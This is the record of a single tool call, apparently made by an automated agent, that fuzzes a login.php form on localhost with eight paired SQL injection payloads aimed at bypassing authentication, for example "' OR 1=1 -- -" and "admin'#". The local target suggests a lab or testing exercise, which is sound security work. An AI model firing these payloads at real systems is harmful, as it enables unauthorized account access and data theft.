# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"password":"{{params::row(p)}}","username":"{{params::row(u)}}"},"fuzztag":true,"max-body-size":1300,"max-requests":8,"method":"POST","timeout":10,"url":"http://127.0.0.1:33003/login.php","variables":{"p":["admin","x","x","x","x","'","x","x"],"u":["admin","admin' -- -","' OR 1=1 -- -","\" OR 1=1 -- -","admin\" -- -","' OR '1'='1","admin'#","admin' OR '1'='1'#"]}},"identifier":"login_sqli_row_paired"}
```

